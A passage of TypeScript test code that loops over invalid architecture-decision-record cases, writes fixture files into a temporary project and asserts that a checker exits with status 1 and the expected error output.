  for (const [slug, adrText, extraFiles, expected] of invalidCases) {
    const bad = sup011Fixture(t);
    bad.write("src/exec.ts", "export const run = 1;\n");
    for (const [file, text] of Object.entries(extraFiles)) bad.write(file, text);
    const id = adrText.match(/^id:\s*(WRK-\d+)/mu)?.[1] ?? "WRK-099";
    bad.write(`.archgate/adrs/${id}-${slug}.md`, adrText);
    const badResult = bad.check();
    assert.equal(badResult.status, 1, `${slug}: ${badResult.output}`);
    assert.match(badResult.output, expected);
  }
});
